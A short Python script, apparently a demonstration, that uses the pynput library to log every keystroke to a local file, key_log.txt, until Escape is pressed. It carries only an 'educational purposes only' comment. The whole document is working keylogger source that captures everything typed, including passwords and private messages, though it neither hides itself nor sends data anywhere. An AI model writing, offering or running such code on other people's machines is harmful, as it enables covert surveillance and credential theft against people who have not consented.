# Keylogger Program using pynput
# For educational purposes only.

from pynput import keyboard

def on_press(key):
    try:
        with open("key_log.txt", "a") as log_file:
            log_file.write(f"{key.char}")
    except AttributeError:
        with open("key_log.txt", "a") as log_file:
            log_file.write(f"[{key}]")
    # Stop listener if Escape key is pressed
    if key == keyboard.Key.esc:
        return False  # This stops the listener

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
